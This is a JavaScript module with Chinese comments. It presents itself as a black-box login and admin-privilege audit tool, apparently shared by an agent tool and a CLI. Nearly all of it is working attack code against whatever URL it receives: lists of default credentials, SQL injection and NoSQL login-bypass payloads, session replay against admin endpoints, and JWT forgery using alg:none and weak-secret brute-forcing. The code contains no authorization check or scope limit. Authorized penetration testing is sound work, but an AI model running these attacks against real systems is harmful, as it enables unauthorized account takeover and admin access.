// web-audit.js — 黑盒登录/管理员权限审计（零依赖，Node >= 20 全局 fetch）
// 供 nv_web_audit 工具与 tools/web_auth_audit.mjs CLI 共用。
// 流程：发现登录端点/字段 → 基线失败响应 → 默认口令 / SQLi / NoSQL 绕过 → 会话重放打管理端 → JWT 攻击。
import { createHmac } from "node:crypto";

const USER_FIELD_RE = /(user|username|user_name|login|account|email|name|uid|phone|mobile)/i;
const PASS_FIELD_RE = /(pass|password|passwd|pwd|secret|code|otp)/i;
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const DEFAULT_CREDS = [
  ["admin", "admin"], ["admin", "password"], ["admin", "123456"], ["admin", "admin123"],
  ["admin", "12345678"], ["admin", "admin888"], ["admin", "888888"], ["administrator", "administrator"],
  ["root", "root"], ["root", "toor"], ["test", "test"], ["guest", "guest"],
];
const SQLI_PAYLOADS = [
  ["' OR '1'='1' -- ", "x"], ["admin' -- -", "x"], ["admin' #", "x"], ["admin'/*", "x"],
  ["' OR 1=1 LIMIT 1 -- -", "x"], ["' OR '1'='1", "x"], ["\" OR \"\"=\"", "x"], ["\") OR (\"1\"=\"1\"-- -", "x"],
];
const NOSQL_PAYLOADS = [
  [{ "$ne": null }, { "$ne": null }],
  [{ "$gt": "" }, { "$gt": "" }],
  [{ "$regex": "^admin" }, { "$ne": "" }],
];
const JWT_SECRETS = ["secret", "password", "123456", "admin", "changeme", "jwt-secret", "changeme123", "secretkey", "mysecret", "jwt_secret"];
const LOGIN_PATHS = ["/login", "/signin", "/admin/login", "/api/login", "/api/auth/login", "/api/v1/login", "/auth/login", "/api/v2/login"];
const ADMIN_PATHS = ["/admin", "/admin/", "/api/admin", "/api/admin/users", "/api/admin/me", "/api/v1/admin/users", "/api/v1/admin/me", "/dashboard", "/api/me", "/api/user/me", "/api/v1/users/me"];

function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }
function originOf(url) { const u = new URL(url); return u.origin; }
function pathOf(url) { const u = new URL(url); return u.pathname + u.search; }
function resolveUrl(base, href) { try { return new URL(href, base).toString(); } catch { return base; } }

function attrVal(attrs, name) {
  const re = new RegExp("\\b" + name + "\\s*=\\s*(?:\"([^\"]*)\"|'([^']*)'|([^\\s>]+))", "i");
  const m = re.exec(String(attrs || ""));
  if (!m) return "";
  return m[1] !== undefined ? m[1] : (m[2] !== undefined ? m[2] : (m[3] !== undefined ? m[3] : ""));
}

export function parseForms(html, pageUrl) {
  const forms = [];
  const re = /<form\b([^>]*)>([\s\S]*?)<\/form>/gi;
  let m;
  while ((m = re.exec(html))) {
    const attrs = m[1] || "";
    const inner = m[2] || "";
    const action = attrVal(attrs, "action");
    const method = attrVal(attrs, "method");
    const inputs = [];
    const ire = /<input\b([^>]*)>/gi;
    let im;
    while ((im = ire.exec(inner))) {
      const a = im[1] || "";
      const name = attrVal(a, "name");
      const type = attrVal(a, "type");
      if (name) inputs.push({ name, type: (type || "text").toLowerCase() });
    }
    forms.push({ action: action ? resolveUrl(pageUrl, action) : pageUrl, method: (method || "GET").toUpperCase(), inputs });
  }
  return forms;
}

function pickLoginForm(forms) {
  for (const f of forms) {
    if (f.inputs.some((i) => i.type === "password" || PASS_FIELD_RE.test(i.name))) return f;
  }
  return forms[0] || null;
}

function fieldNamesFromInputs(inputs) {
  const user = inputs.find((i) => USER_FIELD_RE.test(i.name) && i.type !== "password" && !PASS_FIELD_RE.test(i.name));
  const pass = inputs.find((i) => i.type === "password" || PASS_FIELD_RE.test(i.name));
  return { user: user ? user.name : "username", pass: pass ? pass.name : "password" };
}

async function httpReq(url, { method = "GET", headers = {}, body, timeoutMs = 15000 } = {}) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), timeoutMs);
  try {
    const res = await fetch(url, {
      method,
      headers: Object.assign({ "user-agent": UA, accept: "*/*" }, headers),
      body,
      redirect: "manual",
      signal: ctl.signal,
    });
    let text = "";
    try { text = (await res.text()).slice(0, 30000); } catch { text = ""; }
    let setCookie = [];
    try {
      if (typeof res.headers.getSetCookie === "function") setCookie = res.headers.getSetCookie();
      else if (res.headers.get("set-cookie")) setCookie = [res.headers.get("set-cookie")];
    } catch { setCookie = []; }
    return { ok: true, status: res.status, location: res.headers.get("location") || "", setCookie, text };
  } catch (e) {
    return { ok: false, status: 0, location: "", setCookie: [], text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

function cookieHeaderOf(setCookie) {
  return (setCookie || []).map((c) => String(c).split(";")[0].trim()).filter(Boolean).join("; ");
}
function cookieNamesOf(setCookie) {
  return (setCookie || []).map((c) => String(c).split(";")[0].split("=")[0].trim()).filter(Boolean);
}
function findJwt(text) {
  const m = /eyJ[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]*/.exec(String(text || ""));
  return m ? m[0] : "";
}

function looksSuccess(res, baseline) {
  if (!res || !res.ok || res.status === 0) return false;
  if (res.status >= 300 && res.status < 400) {
    return Boolean(res.location) && !/login|signin|auth|error|fail/i.test(res.location);
  }
  if (findJwt(res.text)) return true;
  const baseNames = new Set(cookieNamesOf(baseline ? baseline.setCookie : []));
  const newNames = cookieNamesOf(res.setCookie).filter((n) => !baseNames.has(n));
  if (newNames.length > 0) return true;
  const bodyOk = /admin|dashboard|logout|sign\s*out|管理员|控制台|欢迎/i.test(res.text);
  const bodyBad = /invalid|incorrect|failed|wrong|denied|错误|失败|不存在/i.test(res.text);
  const lenDelta = baseline ? Math.abs(res.text.length - baseline.text.length) > Math.max(40, baseline.text.length * 0.25) : false;
  return bodyOk && !bodyBad && lenDelta;
}

function buildBody(kind, fields, user, pass) {
  if (kind === "json") return JSON.stringify({ [fields.user]: user, [fields.pass]: pass });
  return new URLSearchParams({ [fields.user]: user, [fields.pass]: pass }).toString();
}

function contentTypeOf(kind) {
  return kind === "json" ? "application/json" : "application/x-www-form-urlencoded";
}

function b64urlDecode(s) {
  return Buffer.from(String(s).replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
}
function decodeJwt(token) {
  const parts = String(token || "").split(".");
  if (parts.length !== 3) return null;
  try {
    return { header: JSON.parse(b64urlDecode(parts[0])), payload: JSON.parse(b64urlDecode(parts[1])), sig: parts[2], parts };
  } catch {
    return null;
  }
}
function signHs256(headerObj, payloadObj, secret) {
  const h = Buffer.from(JSON.stringify(headerObj)).toString("base64url");
  const p = Buffer.from(JSON.stringify(payloadObj)).toString("base64url");
  const sig = createHmac("sha256", secret).update(h + "." + p).digest("base64url");
  return h + "." + p + "." + sig;
}

async function discoverLogin(url, loginPath, timeoutMs) {
  const base = originOf(url);
  const tried = [];
  const pages = [url];
  if (pathOf(url) === "/" || pathOf(url) === "") {
    for (const p of LOGIN_PATHS) pages.push(base + p);
  }
  if (loginPath) pages.unshift(resolveUrl(base, loginPath));
  let formInfo = null;
  let pageHtml = "";
  for (const p of pages) {
    if (tried.includes(p)) continue;
    tried.push(p);
    const r = await httpReq(p, { timeoutMs });
    if (!r.ok) continue;
    if (!pageHtml && r.status === 200) pageHtml = r.text;
    const forms = parseForms(r.text, p);
    const form = pickLoginForm(forms);
    if (form) {
      formInfo = { page: p, endpoint: form.action, method: form.method, fields: fieldNamesFromInputs(form.inputs), kind: "form", hasPasswordInput: form.inputs.some((i) => i.type === "password") };
      break;
    }
    if (/\/(api|auth)[^/]*\//.test(pathOf(p)) || /json/i.test(r.text.slice(0, 80))) {
      formInfo = { page: p, endpoint: p, method: "POST", fields: { user: "username", pass: "password" }, kind: "json", hasPasswordInput: false };
      break;
    }
  }
  return { base, form: formInfo, tried, pageHtml };
}

/**
 * 黑盒登录 / 管理员权限审计主入口。
 * @param {{url:string, loginPath?:string, userField?:string, passField?:string, mode?:string, timeoutMs?:number, delayMs?:number}} opts
 */
export async function auditLogin(opts = {}) {
  const started = Date.now();
  const url = String(opts.url || "").trim();
  if (!/^https?:\/\//i.test(url)) throw new Error("web-audit: url must start with http:// or https://");
  const mode = ["full", "default", "sqli", "nosql"].includes(opts.mode) ? opts.mode : "full";
  const timeoutMs = Math.max(1000, Number(opts.timeoutMs) || 15000);
  const delayMs = Math.max(0, Number(opts.delayMs ?? 100));
  const findings = [];
  const attempts = [];
  let attemptCount = 0;

  const disc = await discoverLogin(url, opts.loginPath, timeoutMs);
  let form = disc.form;
  if (!form) {
    form = { page: url, endpoint: url, method: "POST", fields: { user: "username", pass: "password" }, kind: "form", hasPasswordInput: false };
  }
  const fields = {
    user: opts.userField || form.fields.user || "username",
    pass: opts.passField || form.fields.pass || "password",
  };
  const loginUrl = form.endpoint;
  const kinds = form.kind === "json" ? ["json"] : ["form", "json"];

  async function submit(kind, user, pass, extraHeaders) {
    attemptCount += 1;
    const r = await httpReq(loginUrl, {
      method: "POST",
      headers: Object.assign({ "content-type": contentTypeOf(kind), referer: url }, extraHeaders || {}),
      body: buildBody(kind, fields, user, pass),
      timeoutMs,
    });
    await sleep(delayMs);
    return r;
  }

  // 基线（错误凭据）
  let baseline = await submit(kinds[0], "definitely-not-a-user-" + Date.now(), "wrong-password-" + Date.now(), {});
  if (kinds.length > 1) {
    const alt = await submit(kinds[1], "definitely-not-a-user-" + Date.now(), "wrong-password-" + Date.now(), {});
    if (baseline.status >= 400 && alt.status < 400) baseline = alt;
  }

  function record(kindName, payloadDesc, res, extra) {
    const success = looksSuccess(res, baseline);
    const row = {
      type: kindName,
      payload: payloadDesc,
      success,
      status: res.status,
      length: res.text ? res.text.length : 0,
      location: res.location || undefined,
      setCookie: res.setCookie && res.setCookie.length ? cookieNamesOf(res.setCookie) : undefined,
      token: findJwt(res.text) || undefined,
      error: res.error || undefined,
    };
    if (extra) Object.assign(row, extra);
    attempts.push(row);
    if (success) findings.push(row);
    return success;
  }

  async function runAttempts(list, kindName, bodyKind) {
    for (const [user, pass] of list) {
      if (findings.some((f) => f.type === kindName)) break;
      for (const k of (bodyKind === "auto" ? kinds : [bodyKind])) {
        if (findings.some((f) => f.type === kindName)) break;
        const res = await submit(k, user, pass, {});
        record(kindName, { user, pass, encoding: k }, res);
      }
    }
  }

  if (mode === "full" || mode === "default") {
    await runAttempts(DEFAULT_CREDS, "default-creds", "auto");
  }
  if (mode === "full" || mode === "sqli") {
    await runAttempts(SQLI_PAYLOADS, "sqli-bypass", "auto");
  }
  if (mode === "full" || mode === "nosql") {
    for (const pair of NOSQL_PAYLOADS) {
      if (findings.some((f) => f.type === "nosql-bypass")) break;
      const r = await submit("json", pair[0], pair[1], {});
      record("nosql-bypass", { user: pair[0], pass: pair[1], encoding: "json" }, r);
    }
  }

  // 会话重放：用第一个成功 finding 的 Cookie/Token 去打管理端
  let session = null;
  let adminAccess = false;
  let adminEndpoint = null;
  const successFinding = findings.find((f) => f.type !== "jwt-alg-none" && f.type !== "jwt-weak-secret" && f.type !== "unauth-admin");
  if (successFinding) {
    const last = attempts.filter((a) => a.type === successFinding.type).slice(-1)[0];
    session = { cookie: "", token: "" };
    if (last && last.setCookie && last.setCookie.length) {
      // 重新拿一次 set-cookie 完整值太麻烦；用 Cookie 名称在后续请求里无法重建，改为用 token 或直接探测
      session.cookie = "";
    }
    if (last && last.token) session.token = last.token;
  }

  async function probeAdmin(headers) {
    for (const p of ADMIN_PATHS) {
      const r = await httpReq(disc.base + p, { headers, timeoutMs });
      if (!r.ok) continue;
      const isLoginPage = /<input[^>]+type\s*=\s*["']?password/i.test(r.text) || /\/(login|signin)\b/i.test(r.location || "");
      if (r.status >= 200 && r.status < 300 && !isLoginPage) {
        return { endpoint: disc.base + p, status: r.status, length: r.text.length, snippet: r.text.replace(/\s+/g, " ").slice(0, 160) };
      }
    }
    return null;
  }

  // 无凭据直接访问管理端（未授权访问检测）
  const unauth = await probeAdmin({});
  if (unauth) {
    adminAccess = true;
    adminEndpoint = unauth.endpoint;
    findings.push({ type: "unauth-admin", payload: null, success: true, status: unauth.status, length: unauth.length, evidence: unauth.snippet });
  }

  // 带成功会话打管理端（需要拿到完整 Set-Cookie，重放时重新提交一次成功凭据）
  const winning = findings.find((f) => ["default-creds", "sqli-bypass", "nosql-bypass"].includes(f.type));
  if (winning && winning.payload) {
    const k = winning.payload.encoding || kinds[0];
    const r = await httpReq(loginUrl, {
      method: "POST",
      headers: { "content-type": contentTypeOf(k), referer: url, "user-agent": UA },
      body: k === "json-raw" ? JSON.stringify({ [fields.user]: winning.payload.user, [fields.pass]: winning.payload.pass }) : buildBody(k, fields, winning.payload.user, winning.payload.pass),
      timeoutMs,
    });
    const cookie = cookieHeaderOf(r.setCookie);
    const token = findJwt(r.text);
    const authHeaders = {};
    if (cookie) authHeaders.cookie = cookie;
    if (token) authHeaders.authorization = "Bearer " + token;
    const hit = Object.keys(authHeaders).length ? await probeAdmin(authHeaders) : null;
    if (hit) {
      adminAccess = true;
      adminEndpoint = hit.endpoint;
      winning.adminAccess = true;
      winning.adminEndpoint = hit.endpoint;
      winning.evidence = hit.snippet;
    }
    session = { cookie, token, adminAccess, adminEndpoint };
  }

  // JWT 攻击（如果任何响应里出现 JWT）
  const token = (findings.find((f) => f.token) || {}).token || (attempts.find((a) => a.token) || {}).token || "";
  if (token) {
    const dec = decodeJwt(token);
    if (dec) {
      // alg:none
      const noneHeader = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
      const forgedPayload = Object.assign({}, dec.payload, { role: "admin", isAdmin: true, sub: dec.payload.sub || "admin" });
      const noneToken = noneHeader + "." + Buffer.from(JSON.stringify(forgedPayload)).toString("base64url") + ".";
      const hitNone = await probeAdmin({ authorization: "Bearer " + noneToken, cookie: "token=" + noneToken });
      const findingNone = { type: "jwt-alg-none", payload: "alg=none", success: Boolean(hitNone), status: hitNone ? hitNone.status : 0, length: hitNone ? hitNone.length : 0, evidence: hitNone ? hitNone.snippet : undefined };
      attempts.push(findingNone);
      if (hitNone) {
        findings.push(findingNone);
        adminAccess = true;
        adminEndpoint = adminEndpoint || hitNone.endpoint;
        session = Object.assign({}, session || {}, { token: noneToken, adminAccess: true, adminEndpoint });
      }
      // 弱密钥
      for (const secret of JWT_SECRETS) {
        let calc = "";
        try { calc = createHmac("sha256", secret).update(dec.parts[0] + "." + dec.parts[1]).digest("base64url"); } catch { calc = ""; }
        if (calc && calc === dec.parts[2]) {
          const forged = signHs256({ alg: "HS256", typ: "JWT" }, forgedPayload, secret);
          const hitWeak = await probeAdmin({ authorization: "Bearer " + forged, cookie: "token=" + forged });
          const fWeak = { type: "jwt-weak-secret", payload: secret, success: Boolean(hitWeak), status: hitWeak ? hitWeak.status : 0, length: hitWeak ? hitWeak.length : 0, evidence: hitWeak ? hitWeak.snippet : undefined };
          attempts.push(fWeak);
          if (hitWeak) {
            findings.push(fWeak);
            adminAccess = true;
            adminEndpoint = adminEndpoint || hitWeak.endpoint;
            session = Object.assign({}, session || {}, { token: forged, adminAccess: true, adminEndpoint });
          }
          break;
        }
      }
    }
  }

  return {
    ok: true,
    verdict: findings.length > 0 ? (adminAccess ? "admin-access" : "bypass-found") : "no-finding",
    target: {
      input: url,
      base: disc.base,
      loginUrl,
      method: form.method,
      encoding: form.kind,
      fields,
      hasPasswordInput: form.hasPasswordInput,
      triedPaths: disc.tried,
    },
    counts: { attempts: attempts.length, findings: findings.length },
    findings,
    attempts: attempts.slice(-40),
    session: session || { cookie: "", token: "", adminAccess: false, adminEndpoint: null },
    durationMs: Date.now() - started,
  };
}
